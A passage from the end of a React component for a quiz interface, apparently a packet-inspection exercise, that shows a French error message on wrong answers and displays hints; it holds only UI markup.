                      </button>
                      {errorId === q.id && (
                        <span className="text-rose-700 dark:text-rose-400 font-semibold">
                          Réponse incorrecte, inspectez les paquets.
                        </span>
                      )}
                    </div>
                    {hintShown[q.id] && (
                      <p className="text-xs text-slate-600 dark:text-slate-400 font-mono">
                        Indice : {q.hint}
                      </p>
                    )}
                  </>
                )}
              </form>
            );
          })}
        </div>
      </section>
    </div>
  );
};
